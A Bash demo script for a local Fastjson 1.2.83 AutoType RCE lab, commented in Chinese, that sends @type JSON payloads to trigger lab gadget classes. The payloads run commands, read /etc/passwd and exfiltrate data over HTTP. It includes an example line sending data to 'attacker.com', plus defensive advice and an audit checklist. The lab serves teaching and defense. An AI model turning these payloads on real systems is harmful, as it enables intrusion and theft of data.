#!/usr/bin/env bash
set -euo pipefail

# Fastjson 1.2.83 AutoType RCE Lab - 演示脚本
# 用法: ./scripts/demo.sh [payload_type]
#   payload_type: basic | file | http | multi | safe | audit | all

base_url="${FASTJSON_LAB_URL:-http://127.0.0.1:18080}"
mock_port="${MOCK_HTTP_PORT:-9090}"
marker_file="/tmp/fastjson-rce-marker.txt"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'

print_header() {
    echo ""
    echo -e "${BLUE}═══════════════════════════════════════════════════════${NC}"
    echo -e "${BLUE}  $1${NC}"
    echo -e "${BLUE}═══════════════════════════════════════════════════════${NC}"
    echo ""
}

print_step() {
    local step="$1"
    local msg="${2:-}"
    if [ -n "$msg" ]; then
        echo -e "${YELLOW}[Step $step] $msg${NC}"
    else
        echo -e "${YELLOW}$1${NC}"
    fi
}

print_success() {
    echo -e "${GREEN}✓ $1${NC}"
}

print_fail() {
    echo -e "${RED}✗ $1${NC}"
}

wait_for_service() {
    print_step "等待服务启动..."
    for i in $(seq 1 60); do
        if curl -fsS "${base_url}/actuator/health" >/dev/null 2>&1; then
            print_success "服务已就绪: ${base_url}"
            return 0
        fi
        sleep 1
    done
    print_fail "服务未在 60 秒内启动，请检查 Docker 容器状态"
    docker compose logs fastjson-rce-lab || true
    exit 1
}

cleanup_marker() {
    rm -f "$marker_file"
}

demo_basic() {
    print_header "演示 1: 基础 Fastjson AutoType RCE"

    cleanup_marker

    print_step "1/5: 检查服务健康状态"
    curl -fsS "${base_url}/actuator/health" | python3 -m json.tool 2>/dev/null || \
        curl -fsS "${base_url}/actuator/health"
    print_success "服务正常"
    echo ""

    print_step "2/5: 构造恶意 JSON Payload（含 @type 字段）"
    local payload='{"@type":"lab.fastjson.vuln.DemoRceGadget","markerPath":"/tmp/fastjson-rce-marker.txt"}'
    echo -e "${YELLOW}Payload:${NC}"
    echo "  $payload" | fold -w 72 | sed 's/^/  /'
    echo ""

    print_step "3/5: 向 /parse 发送 POST 请求触发漏洞"
    local response
    response=$(curl -fsS \
        -H 'Content-Type: application/json' \
        -d "$payload" \
        "${base_url}/parse")
    echo "$response" | python3 -m json.tool 2>/dev/null || echo "$response"
    print_success "Payload 已触发"
    echo ""

    print_step "4/5: 通过 /marker 端点验证命令执行结果"
    curl -fsS "${base_url}/marker" | python3 -m json.tool 2>/dev/null || \
        curl -fsS "${base_url}/marker"
    echo ""

    print_step "5/5: 查看容器内实际 marker 文件内容"
    docker compose exec fastjson-rce-lab cat /tmp/fastjson-rce-marker.txt 2>/dev/null || \
        print_fail "Marker 文件未找到"
    echo ""

    print_header "✅ 演示完成"
    echo "关键发现:"
    echo "  - JSON 中的 \"@type\" 被 Fastjson 解析为特殊关键字"
    echo "  - Fastjson 根据 @type 值实例化了 DemoRceGadget 类"
    echo "  - setter 方法中的副作用代码被执行"
}

demo_file_protocol() {
    print_header "演示 2: File 协议 RCE — 任意文件读取"
    echo -e "${CYAN}原理：利用 Fastjson AutoType + java.io.BufferedReader/FileReader${NC}"
    echo "    无需第三方 gadget，仅使用 JDK 内置类读取任意文件"
    echo ""

    cleanup_marker

    print_step "1/4: 发送文件读取 Payload"
    local payload='{"@type":"lab.fastjson.vuln.FileReadGadget","filePath":"/etc/passwd"}'
    echo -e "${YELLOW}Payload:${NC}"
    echo "  $payload" | fold -w 72 | sed 's/^/  /'
    echo ""

    print_step "2/4: 触发漏洞"
    local response
    response=$(curl -fsS \
        -H 'Content-Type: application/json' \
        -d "$payload" \
        "${base_url}/parse")
    echo "$response" | python3 -m json.tool 2>/dev/null || echo "$response"
    print_success "文件读取成功"
    echo ""

    print_step "3/4: 通过 /marker 端点查看读取结果"
    curl -fsS "${base_url}/marker" | python3 -m json.tool 2>/dev/null || \
        curl -fsS "${base_url}/marker"
    echo ""

    print_step "4/4: 查看容器内实际 marker 文件内容"
    echo -e "${GREEN}--- /tmp/fastjson-rce-marker.txt ---${NC}"
    docker compose exec fastjson-rce-lab cat /tmp/fastjson-rce-marker.txt 2>/dev/null || true
    echo -e "${GREEN}--- end ---${NC}"
    echo ""

    print_header "✅ 演示完成"
    echo "攻击链:"
    echo "  ① 攻击者提交 {\"@type\":\"...FileReadGadget\",\"filePath\":\"/etc/passwd\"}"
    echo "  ② Fastjson 实例化 FileReadGadget"
    echo "  ③ setter 调用 BufferedReader(FileReader(path))"
    echo "  ④ 任意文件内容被写入 marker 文件 → 信息泄露"
    echo ""
    echo "⚠️  真实攻击中，攻击者可读取 /etc/shadow、应用密钥、数据库配置等敏感文件"
}

demo_http_protocol() {
    print_header "演示 3: HTTP 协议 RCE — 数据外带"
    echo -e "${CYAN}原理：利用 Fastjson AutoType + java.net.URL/HttpURLConnection${NC}"
    echo "    无需第三方 gadget，仅使用 JDK 内置类向攻击者服务器发送数据"
    echo ""

    cleanup_marker

    # 检查 mock server 是否运行
    if ! curl -fsS "http://127.0.0.1:${mock_port}/" >/dev/null 2>&1; then
        print_step "0/4: Mock HTTP Server 未运行，尝试启动..."
        # 先编译 MockHttpServer
        mvn -q compile -DskipTests 2>/dev/null || true
        # 在后台运行 mock server
        java -cp target/classes lab.fastjson.vuln.MockHttpServer &
        MOCK_PID=$!
        sleep 2
        if curl -fsS "http://127.0.0.1:${mock_port}/" >/dev/null 2>&1; then
            print_success "Mock HTTP Server 已启动 (PID: $MOCK_PID)"
        else
            print_fail "无法启动 Mock HTTP Server"
            echo "Mock server 需要额外端口 ${mock_port}，跳过此演示"
            return 0
        fi
    else
        print_success "Mock HTTP Server 已就绪: http://127.0.0.1:${mock_port}"
    fi
    echo ""

    print_step "1/4: 发送 HTTP 外带 Payload（使用 Docker 网络地址）"
    local payload="{\"@type\":\"lab.fastjson.vuln.HttpExfilGadget\",\"targetUrl\":\"http://mock-http-server:9090/exfil\"}"
    echo -e "${YELLOW}Payload:${NC}"
    echo "  $payload" | fold -w 72 | sed 's/^/  /'
    echo ""

    print_step "2/4: 触发漏洞（容器向 mock server 发起 HTTP 请求）"
    local response
    response=$(curl -fsS \
        -H 'Content-Type: application/json' \
        -d "$payload" \
        "${base_url}/parse")
    echo "$response" | python3 -m json.tool 2>/dev/null || echo "$response"
    print_success "HTTP 请求已发出"
    echo ""

    print_step "3/4: 查看 Mock Server 收到的请求日志"
    echo -e "${GREEN}--- Mock Server Access Log ---${NC}"
    if [ -f "/tmp/fastjson-http-exfil.log" ]; then
        cat /tmp/fastjson-http-exfil.log
    else
        print_fail "Mock Server 日志未找到"
    fi
    echo -e "${GREEN}--- end ---${NC}"
    echo ""

    print_step "4/4: 查看容器内 marker 文件记录"
    echo -e "${GREEN}--- /tmp/fastjson-rce-marker.txt ---${NC}"
    docker compose exec fastjson-rce-lab tail -5 /tmp/fastjson-rce-marker.txt 2>/dev/null || true
    echo -e "${GREEN}--- end ---${NC}"
    echo ""

    print_header "✅ 演示完成"
    echo "攻击链:"
    echo "  ① 攻击者提交 {\"@type\":\"...HttpExfilGadget\",\"targetUrl\":\"http://attacker.com/exfil\"}"
    echo "  ② Fastjson 实例化 HttpExfilGadget"
    echo "  ③ setter 调用 new URL(targetUrl) + HttpURLConnection"
    echo "  ④ 敏感数据（hostname/user/cwd/os）作为 query 参数发送到攻击者服务器"
    echo ""
    echo "⚠️  真实攻击中，这可用于 SSRF、数据窃取、C2 回连、DNS/HTTP 外带通道"
}

demo_multi_payload() {
    print_header "演示 4: 多属性 setter 副作用"

    cleanup_marker

    print_step "1/3: 发送包含多个属性的 Payload"
    local payload='{"@type":"lab.fastjson.vuln.DemoRceGadget","markerPath":"/tmp/fastjson-rce-marker.txt","command":"whoami","logPath":"/tmp/fastjson-rce-demo.log"}'
    echo -e "${YELLOW}Payload:${NC}"
    echo "  $payload" | fold -w 72 | sed 's/^/  /'
    echo ""

    print_step "2/3: 触发多 setter 副作用"
    local response
    response=$(curl -fsS \
        -H 'Content-Type: application/json' \
        -d "$payload" \
        "${base_url}/parse")
    echo "$response" | python3 -m json.tool 2>/dev/null || echo "$response"
    print_success "多属性 setter 全部触发"
    echo ""

    print_step "3/3: 查看日志文件"
    docker compose exec fastjson-rce-lab cat /tmp/fastjson-rce-demo.log 2>/dev/null || \
        print_fail "日志文件不存在"
    echo ""

    print_header "✅ 演示完成"
    echo "说明: Fastjson 在反序列化时会调用所有匹配属性的 setter，"
    echo "      每个 setter 中的副作用都会独立执行。"
}

demo_safe_mode() {
    print_header "演示 5: SafeMode 防御效果对比"

    echo -e "${YELLOW}此演示需要修改应用配置启用 SafeMode 后重启服务。${NC}"
    echo ""
    echo "方法 A: 环境变量方式（推荐）"
    echo "  FASTJSON_SAFE_MODE=true docker compose up -d --build"
    echo ""
    echo "方法 B: 直接编辑 application.properties"
    echo "  设置: spring.autoconfigure.exclude=org.springframework.boot.autoconfigure.security.servlet.SecurityAutoConfiguration"
    echo "  或在代码中禁用 autoType"
    echo ""
    echo "启用 SafeMode 后，相同 Payload 会被拒绝:"
    echo '  {"@type":"lab.fastjson.vuln.DemoRceGadget",...}'
    echo "  → JSONException: safeMode is enabled"
    echo ""
    echo "方法 C: 使用 Feature.IgnoreAutoType"
    echo "  JSON.parseObject(body, Object.class, Feature.IgnoreAutoType)"
    echo "  → @type 被视为普通数据键，不会触发类实例化"
    echo ""

    print_header "💡 防御建议"
    echo "  1. 升级到 Fastjson2（不再支持 AutoType 危险特性）"
    echo "  2.  Legacy 1.x: ParserConfig.getGlobalInstance().setSafeMode(true)"
    echo "  3.  Legacy 1.x: 使用 noneautotype 构建版本"
    echo "  4.  在 API 边界过滤包含 @type 的不可信 JSON"
    echo "  5.  避免将 JSON 解析为 Object/Map 等泛型类型"
}

demo_code_audit() {
    print_header "审计指南: 漏洞代码分析"

    echo -e "${GREEN}【攻击入口】ParseController.java${NC}"
    echo "  位置: src/main/java/lab/fastjson/web/ParseController.java"
    echo "  漏洞代码:"
    echo '    Object parsed = JSON.parseObject(body, Object.class, Feature.SupportAutoType);'
    echo ""

    echo -e "${GREEN}【配置】FastjsonRceLabApplication.java${NC}"
    echo '  ParserConfig.getGlobalInstance().setAutoTypeSupport(true);'
    echo '  ParserConfig.getGlobalInstance().addAccept("lab.fastjson.");'
    echo ""

    echo -e "${GREEN}【Gadget 列表】${NC}"
    echo "  DemoRceGadget.java    — 命令执行（id/whoami/hostname/date/uname -a）"
    echo "  FileReadGadget.java   — 任意文件读取（File + BufferedReader）"
    echo "  HttpExfilGadget.java  — HTTP 数据外带（URL + HttpURLConnection）"
    echo ""

    echo -e "${YELLOW}Fastjson AutoType 攻击链:${NC}"
    echo "  ① 攻击者提交含 @type 的 JSON"
    echo "  ② JSON.parseObject() 检测到 @type 特殊键"
    echo "  ③ ParserConfig.checkAutoType() 解析类名"
    echo "  ④ 如果类在白名单/允许前缀内，则加载该类"
    echo "  ⑤ JavaBeanDeserializer 通过 setter/构造函数绑定属性"
    echo "  ⑥ setter 中的恶意代码执行"
    echo ""

    print_header "🔍 防御审计清单"
    echo "  □ 搜索代码中的 JSON.parseObject / JSON.parse"
    echo "  □ 检查 ParserConfig.setAutoTypeSupport / addAccept"
    echo "  □ 确认是否启用了 SafeMode"
    echo "  □ 检查是否有 Feature.SupportAutoType 或 Feature.IgnoreAutoType"
    echo "  □ 审查 @type 相关 deserializer 和 checkHandler"
}

# ==================== 主入口 ====================

main() {
    print_header "Fastjson 1.2.83 AutoType RCE Lab"
    echo "根据长亭安全应急响应中心通告 + 微步在线分析复现"
    echo "目标: 演示 Fastjson AutoType 漏洞的攻击链与防御"
    echo ""

    wait_for_service

    case "${1:-basic}" in
        basic)
            demo_basic
            ;;
        file)
            demo_file_protocol
            ;;
        http)
            demo_http_protocol
            ;;
        multi)
            demo_multi_payload
            ;;
        safe)
            demo_safe_mode
            ;;
        audit)
            demo_code_audit
            ;;
        all)
            demo_basic
            demo_file_protocol
            demo_http_protocol
            demo_multi_payload
            demo_safe_mode
            demo_code_audit
            ;;
        *)
            echo "用法: $0 [basic|file|http|multi|safe|audit|all]"
            echo ""
            echo "  basic  - 基础 RCE 演示（默认）"
            echo "  file   - File 协议 RCE（任意文件读取）"
            echo "  http   - HTTP 协议 RCE（数据外带/C2 回连）"
            echo "  multi  - 多属性 setter 副作用演示"
            echo "  safe   - SafeMode 防御效果对比"
            echo "  audit  - 漏洞代码审计指南"
            echo "  all    - 运行所有演示"
            exit 1
            ;;
    esac
}

main "$@"
